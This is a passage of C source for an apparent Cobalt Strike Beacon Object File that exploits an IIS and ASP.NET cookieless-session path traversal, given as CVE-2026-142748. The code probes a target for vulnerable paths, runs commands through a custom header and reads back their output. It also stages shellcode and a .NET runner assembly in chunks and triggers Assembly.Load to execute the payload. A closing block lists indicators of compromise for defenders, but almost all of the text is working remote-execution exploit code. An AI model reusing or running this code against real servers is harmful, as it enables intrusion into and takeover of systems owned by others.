                BeaconPrintf(CALLBACK_OUTPUT, "\n[*] Spawn sent (HTTP %d)", s1);
                foundIdx = i;
                break;
            }
        }
        KERNEL32$HeapFree(hHeap, 0, encSpawn);
        KERNEL32$HeapFree(hHeap, 0, xcHdr);
        if (foundIdx < 0) { BeaconPrintf(CALLBACK_OUTPUT, "\n[-] Not vulnerable"); goto cleanup; }

        KERNEL32$Sleep(500);

        int readBaseLen = MSVCRT$strlen(VB_READ_BASE);
        char readVb[512];
        MSVCRT$memcpy(readVb, VB_READ_BASE, readBaseLen);
        MSVCRT$_snprintf(readVb + readBaseLen, 512 - readBaseLen, "%d:" RQ, tick);

        char *encRead = url_encode_dinosn(hHeap, readVb);
        if (!encRead) { BeaconPrintf(CALLBACK_ERROR, "encode read failed"); goto cleanup; }
        char *readPath = build_path(hHeap, encRead, foundIdx);
        KERNEL32$HeapFree(hHeap, 0, encRead);
        if (!readPath) { BeaconPrintf(CALLBACK_ERROR, "build read path failed"); goto cleanup; }

        MSVCRT$memset(resp, 0, 16384);
        int s2 = raw_http_get(hHeap, hostBuf, port, readPath, NULL, resp, 16384);
        KERNEL32$HeapFree(hHeap, 0, readPath);

        if (s2 == 200) {
            char *body = MSVCRT$strstr(resp, "\r\n\r\n");
            if (body) {
                body += 4;
                BeaconPrintf(CALLBACK_OUTPUT, "\n[+] Command output:\n%s", body);
            } else {
                BeaconPrintf(CALLBACK_OUTPUT, "\n[+] HTTP 200 (empty body)");
            }
        } else {
            BeaconPrintf(CALLBACK_ERROR, "[-] Read failed (HTTP %d)", s2);
        }
        goto cleanup;
    }

    const char *stage2Data = cleanSc;
    int stage2Len = cleanLen;

    /* Step 2a: If shellcode mode, chunk raw sc to Application key "s".
       First chunk doubles as path probe (saves 1 compilation vs separate CHECK). */
    if (mode == 2) {
        int scBaseLen = MSVCRT$strlen(VB_CHUNK_SC_BASE);
        int scChunks = (cleanLen + CHUNK_SIZE - 1) / CHUNK_SIZE;
        int scOk = 0;

        /* Build first chunk VB + header for path probing */
        char vb0[512];
        MSVCRT$memcpy(vb0, VB_CHUNK_SC_BASE, scBaseLen);
        MSVCRT$_snprintf(vb0 + scBaseLen, 512 - scBaseLen, "%d:" RQ, 0);
        char *enc0 = url_encode_dinosn(hHeap, vb0);
        if (!enc0) { BeaconPrintf(CALLBACK_ERROR, "encode sc0 failed"); goto cleanup; }

        int firstLen = cleanLen < CHUNK_SIZE ? cleanLen : CHUNK_SIZE;
        int hdr0Sz = firstLen + 16;
        char *xsHdr0 = (char*)KERNEL32$HeapAlloc(hHeap, 0, hdr0Sz);
        if (!xsHdr0) { KERNEL32$HeapFree(hHeap, 0, enc0); goto cleanup; }
        MSVCRT$_snprintf(xsHdr0, hdr0Sz, "X-S: ");
        MSVCRT$memcpy(xsHdr0 + 5, cleanSc, firstLen);
        xsHdr0[5 + firstLen] = 0;

        for (int i = 0; i < WINSXS_COUNT + FW_COUNT; i++) {
            char *path = build_path(hHeap, enc0, i);
            if (!path) continue;
            MSVCRT$memset(resp, 0, 16384);
            int status = raw_http_get(hHeap, hostBuf, port, path, xsHdr0, resp, 16384);
            KERNEL32$HeapFree(hHeap, 0, path);
            if (status == 200 || status == 500) {
                foundIdx = i;
                scOk = 1;
                const char *pname = (i < WINSXS_COUNT) ? WINSXS[i] : FW_PATHS[i - WINSXS_COUNT];
                BeaconPrintf(CALLBACK_OUTPUT, "\n[+] Target vulnerable (path %d)\n    %s", i+1, pname);
                BeaconPrintf(CALLBACK_OUTPUT, "\n[*] Raw shellcode — chunking to key 's' (%d chunks)...", scChunks);
                BeaconPrintf(CALLBACK_OUTPUT, "\n    sc chunk 1/%d (HTTP %d)", scChunks, status);
                break;
            }
        }
        KERNEL32$HeapFree(hHeap, 0, enc0);
        KERNEL32$HeapFree(hHeap, 0, xsHdr0);
        if (foundIdx < 0) { BeaconPrintf(CALLBACK_OUTPUT, "\n[-] Not vulnerable"); goto cleanup; }

        /* Remaining sc chunks (1..N-1) on discovered path */
        for (int c = 1; c < scChunks; c++) {
            int offset = c * CHUNK_SIZE;
            int thisLen = cleanLen - offset;
            if (thisLen > CHUNK_SIZE) thisLen = CHUNK_SIZE;

            char vbBuf[512];
            MSVCRT$memcpy(vbBuf, VB_CHUNK_SC_BASE, scBaseLen);
            MSVCRT$_snprintf(vbBuf + scBaseLen, 512 - scBaseLen, "%d:" RQ, c);

            char *encChunk = url_encode_dinosn(hHeap, vbBuf);
            if (!encChunk) break;
            char *path = build_path(hHeap, encChunk, foundIdx);
            KERNEL32$HeapFree(hHeap, 0, encChunk);
            if (!path) break;

            int hdrSz = thisLen + 16;
            char *xsHdr = (char*)KERNEL32$HeapAlloc(hHeap, 0, hdrSz);
            if (!xsHdr) { KERNEL32$HeapFree(hHeap, 0, path); break; }
            MSVCRT$_snprintf(xsHdr, hdrSz, "X-S: ");
            MSVCRT$memcpy(xsHdr + 5, cleanSc + offset, thisLen);
            xsHdr[5 + thisLen] = 0;

            MSVCRT$memset(resp, 0, 16384);
            int status = raw_http_get(hHeap, hostBuf, port, path, xsHdr, resp, 16384);
            KERNEL32$HeapFree(hHeap, 0, path);
            KERNEL32$HeapFree(hHeap, 0, xsHdr);

            if (status == 200 || status == 500) {
                scOk++;
                BeaconPrintf(CALLBACK_OUTPUT, "\n    sc chunk %d/%d (HTTP %d)", c+1, scChunks, status);
            } else {
                BeaconPrintf(CALLBACK_ERROR, "\n    sc chunk %d/%d FAILED (HTTP %d)", c+1, scChunks, status);
                break;
            }
        }
        if (scOk != scChunks) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Shellcode chunk delivery failed at %d/%d", scOk, scChunks);
            goto cleanup;
        }
        BeaconPrintf(CALLBACK_OUTPUT, "\n[+] Shellcode staged (%d chunks to key 's')", scChunks);

        stage2Data = SC_RUNNER_B64;
        stage2Len = SC_RUNNER_B64_LEN;
        BeaconPrintf(CALLBACK_OUTPUT, "\n[*] Loading runner assembly (%d bytes b64)...", stage2Len);
    }

    /* Step 2b: Chunk runner assembly to Application key "x" */
    {
        int baseLen = MSVCRT$strlen(VB_CHUNK_BASE);
        int numChunks = (stage2Len + CHUNK_SIZE - 1) / CHUNK_SIZE;
        int chunkOk = 0;

        for (int c = 0; c < numChunks; c++) {
            int offset = c * CHUNK_SIZE;
            int thisLen = stage2Len - offset;
            if (thisLen > CHUNK_SIZE) thisLen = CHUNK_SIZE;

            char vbBuf[512];
            MSVCRT$memcpy(vbBuf, VB_CHUNK_BASE, baseLen);
            MSVCRT$_snprintf(vbBuf + baseLen, 512 - baseLen, "%d:" RQ, c + 1000);

            char *encChunk = url_encode_dinosn(hHeap, vbBuf);
            if (!encChunk) break;
            char *path = build_path(hHeap, encChunk, foundIdx);
            KERNEL32$HeapFree(hHeap, 0, encChunk);
            if (!path) break;

            int hdrSz = thisLen + 16;
            char *xsHdr = (char*)KERNEL32$HeapAlloc(hHeap, 0, hdrSz);
            if (!xsHdr) { KERNEL32$HeapFree(hHeap, 0, path); break; }
            MSVCRT$_snprintf(xsHdr, hdrSz, "X-S: ");
            MSVCRT$memcpy(xsHdr + 5, stage2Data + offset, thisLen);
            xsHdr[5 + thisLen] = 0;

            MSVCRT$memset(resp, 0, 16384);
            int status = raw_http_get(hHeap, hostBuf, port, path, xsHdr, resp, 16384);
            KERNEL32$HeapFree(hHeap, 0, path);
            KERNEL32$HeapFree(hHeap, 0, xsHdr);

            if (status == 200 || status == 500) {
                chunkOk++;
                BeaconPrintf(CALLBACK_OUTPUT, "\n    chunk %d/%d sent (HTTP %d)", c+1, numChunks, status);
            } else {
                BeaconPrintf(CALLBACK_ERROR, "\n    chunk %d/%d FAILED (HTTP %d)", c+1, numChunks, status);
                break;
            }
        }

        if (chunkOk != numChunks) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Chunk delivery failed at %d/%d", chunkOk, numChunks);
            goto cleanup;
        }
        BeaconPrintf(CALLBACK_OUTPUT, "\n[+] All %d chunks delivered to key 'x'", numChunks);
    }

    /* Step 3: Assembly.Load (tick nonce so it fires on repeat runs) */
    {
        int loadTick = (int)KERNEL32$GetTickCount();
        int loadBaseLen = MSVCRT$strlen(VB_LOAD_BASE);
        char loadVb[512];
        MSVCRT$memcpy(loadVb, VB_LOAD_BASE, loadBaseLen);
        MSVCRT$_snprintf(loadVb + loadBaseLen, 512 - loadBaseLen, "%d:" RQ, loadTick);

        char *encLoad = url_encode_dinosn(hHeap, loadVb);
        if (!encLoad) { BeaconPrintf(CALLBACK_ERROR, "encode load failed"); goto cleanup; }

        char *path = build_path(hHeap, encLoad, foundIdx);
        KERNEL32$HeapFree(hHeap, 0, encLoad);
        if (!path) { BeaconPrintf(CALLBACK_ERROR, "build load path failed"); goto cleanup; }

        MSVCRT$memset(resp, 0, 16384);
        int status = raw_http_get(hHeap, hostBuf, port, path, NULL, resp, 16384);
        KERNEL32$HeapFree(hHeap, 0, path);

        if (status == 200 || status == 500) {
            BeaconPrintf(CALLBACK_OUTPUT, "\n[+] Assembly.Load sent (HTTP %d) — payload running", status);
        } else {
            char *body = MSVCRT$strstr(resp, "\r\n\r\n");
            if (body) { body += 4; body[300] = 0; }
            BeaconPrintf(CALLBACK_ERROR, "[-] Load failed (HTTP %d)\n%.300s", status, body ? body : "(no body)");
        }
    }

cleanup:
    /* IOC summary for red team reporting */
    if (foundIdx >= 0) {
        const char *iocPath = (foundIdx < WINSXS_COUNT)
            ? WINSXS[foundIdx] : FW_PATHS[foundIdx - WINSXS_COUNT];
        BeaconPrintf(CALLBACK_OUTPUT,
            "\n\n--- IOCs (Blue Team Indicators) ---"
            "\n  CVE           : CVE-2026-142748 (IIS + ASP.NET cookieless session path traversal)"
            "\n  Target        : %s:%d"
            "\n  IIS Path      : %s"
            "\n  URL Pattern   : /(X(A))/<encoded_vb>/.../.../Windows/WinSxS/<path>/default.aspx"
            "\n  Process Chain : w3wp.exe -> vbc.exe (ASP.NET dynamic compilation)%s"
            "\n  HTTP Headers  : %s"
            "\n  IIS Logs      : GET requests with cookieless session token /(X(...))/  and ../ traversal"
            "\n  Temp Files    : %%WINDIR%%\\Microsoft.NET\\Framework64\\v4.0.30319\\Temporary ASP.NET Files\\",
            hostBuf, port, iocPath,
            (mode == 1) ? "\n                  w3wp.exe -> cmd.exe (command execution)" :
            (mode == 2) ? "\n                  w3wp.exe -> VirtualAlloc RWX + CreateThread (shellcode)" : "",
            (mode == 1) ? "X-C (command)" :
            (mode == 2) ? "X-S (shellcode/runner chunks)" : "none");
    }
    KERNEL32$HeapFree(hHeap, 0, resp);
    if (cleanSc) KERNEL32$HeapFree(hHeap, 0, cleanSc);
    WS2_32$WSACleanup();
    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] Done");
}
